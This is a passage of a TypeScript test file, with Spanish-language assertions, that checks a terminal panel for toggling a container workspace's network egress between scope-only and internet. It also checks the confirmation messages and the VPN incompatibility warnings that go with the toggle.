  ok([(s: any) => { s.exec.egress = "open"; }, (s: any) => { s.exec.egress = null; }, (s: any) => { s.exec.egress = 1; }, (s: any) => { s.exec = { mode: "os", state: null, reason: "", egress: "internet" }; }].every((f) => !mut(f)), "052-AC9: parsePanelState rechaza exec.egress inválido o en modo os");
  // panelTick propaga io.egressMode
  rt.exec = { state: "lista", reason: "" };
  const io: PanelIo = { theme: () => ({ appearance: "dark", noColor: false, roles: {} }), ledger: () => null, gitRefresh: () => {}, git: () => null, compaction: () => false, workspace: () => null, reportUrl: () => null,
    execMode: () => "toolbox", egressCount: () => 1, egressMode: () => "internet", usage: () => ({ pct: null, window: null, model: "m", branch: "b" }), write: () => {}, mountBar: () => {} };
  ok(panelTick(true, io, rt, 1000)?.exec?.egress === "internet", "052-AC9: panelTick publica io.egressMode");

  // Overlay /gekko-policy: egressRow, egressConfirmLines, execConfirmLines con egress y policyOverlayBody
  req("REQ-TUI-028");
  const erScope = egressRow({ mode: "toolbox", state: "lista", egress: "scope", workspace: "acme", vpn: false });
  const erInet = egressRow({ mode: "toolbox", state: "lista", egress: "internet", workspace: "acme", vpn: false });
  const erVpn = egressRow({ mode: "toolbox", state: "lista", egress: "scope", workspace: "acme", vpn: true });
  ok(erScope.action === "to-internet" && /sólo scope/.test(erScope.label) && erInet.action === "to-scope" && /internet \(LAN bloq\.\)/.test(erInet.label), "052-AC5: egressRow alterna to-internet y to-scope en toolbox lista");
  ok(erVpn.action === "to-internet" && /GEKKO_OVPN/.test(erVpn.hint), "052-AC3: egressRow avisa incompatibilidad con GEKKO_OVPN");
  ok(egressRow({ mode: "os", state: null, egress: "scope", workspace: "acme", vpn: false }).action === "none" && egressRow({ mode: "toolbox", state: "caída", egress: "scope", workspace: "acme", vpn: false }).action === "none" && egressRow({ mode: "toolbox", state: "lista", egress: "scope", workspace: null, vpn: false }).action === "none" && egressRow({ mode: "toolbox", state: "lista", egress: "scope", workspace: "acme", vpn: false, switching: true }).action === "none", "052-AC5: egressRow no es accionable fuera de toolbox lista o sin workspace o cambiando");

  const cInet = egressConfirmLines({ action: "to-internet", workspace: "acme", netContainer: "gekko-net-acme", vpn: false }, 90);
  const cInetTxt = cInet.lines.join("\n");
  ok(cInet.canConfirm === true && /internet público IPv4 y DNS/.test(cInetTxt) && /puente del operador/.test(cInetTxt) && /LAN\/privadas\/Tailscale/.test(cInetTxt) && /s confirma/.test(cInetTxt), "052-AC5/AC10: confirmación hacia internet advierte qué se abre, qué sigue bloqueado y que aplica al puente del operador (051)");
  const cVpn = egressConfirmLines({ action: "to-internet", workspace: "acme", netContainer: "gekko-net-acme", vpn: true }, 90);
  ok(cVpn.canConfirm === false && /GEKKO_OVPN/.test(cVpn.lines.join("\n")) && /s no disponible/.test(cVpn.lines.join("\n")), "052-AC3: con GEKKO_OVPN la confirmación hacia internet no ofrece `s`");
  const cBack = egressConfirmLines({ action: "to-scope", workspace: "acme", netContainer: "gekko-net-acme", vpn: false }, 90);
  ok(cBack.canConfirm === true && /corta internet público y DNS/.test(cBack.lines.join("\n")) && /puente del operador/.test(cBack.lines.join("\n")), "052-AC5/AC10: confirmación hacia scope indica corte inmediato para shells y puente del operador");

  const ecPlain = execConfirmLines({ action: "to-toolbox", workspace: "acme", container: "gekko-tb-acme", realDir: "/work/acme", dirIsSymlink: false, vpn: false, plan: "create", hostShells: 0 });
  const ecInetVpn = execConfirmLines({ action: "to-toolbox", workspace: "acme", container: "gekko-tb-acme", realDir: "/work/acme", dirIsSymlink: false, vpn: true, plan: "create", hostShells: 0, egress: "internet" });
  const ecSavedVpn = execConfirmLines({ action: "to-toolbox", workspace: "acme", container: "gekko-tb-acme", realDir: "/work/acme", dirIsSymlink: false, vpn: true, vpnLabel: "htb.ovpn", plan: "create", hostShells: 0 });
  const ecInetOk = execConfirmLines({ action: "to-toolbox", workspace: "acme", container: "gekko-tb-acme", realDir: "/work/acme", dirIsSymlink: false, vpn: false, plan: "create", hostShells: 0, egress: "internet" });
  ok(ecPlain.canConfirm === true && !ecPlain.lines.join("\n").includes("salida"), "052-AC1: execConfirmLines sin egress es idéntico al de antes");
  ok(ecSavedVpn.canConfirm === true && /sí \(htb\.ovpn\)/.test(ecSavedVpn.lines.join("\n")), "053-AC7: execConfirmLines muestra el nombre del .ovpn guardado del workspace");
  ok(ecInetOk.canConfirm === true && /salida\s+internet/.test(ecInetOk.lines.join("\n")), "052-AC9: execConfirmLines con egress=internet muestra la salida");
  ok(ecInetVpn.canConfirm === false && /GEKKO_OVPN/.test(ecInetVpn.lines.join("\n")), "052-AC3: execConfirmLines bloquea `s` si el workspace tiene salida internet y GEKKO_OVPN está definida");

  const pRows = policyRows("default", [], 0), vRows = viewRows(true), eRow = execRow({ mode: "toolbox", state: "lista", reason: "", workspace: "acme" });
  const bodyOld = policyOverlayBody(pRows, vRows, pRows.length + vRows.length, eRow);
  const bodyNew = policyOverlayBody(pRows, vRows, pRows.length + vRows.length, eRow, erScope);
  const bodyExecLast = policyOverlayBody(pRows, vRows, pRows.length + vRows.length + 1, eRow, erScope);
  ok(bodyNew.length === bodyOld.length + 3 && bodyNew.some((l) => l.includes("› salida: sólo scope")) && bodyNew.some((l) => l.includes(erScope.hint)) && bodyExecLast.some((l) => l.includes("› toolbox · lista")), "052-AC5: policyOverlayBody muestra el bloque de salida antes de ejecución (dejando ejecución última) y su pista al seleccionarla");
}
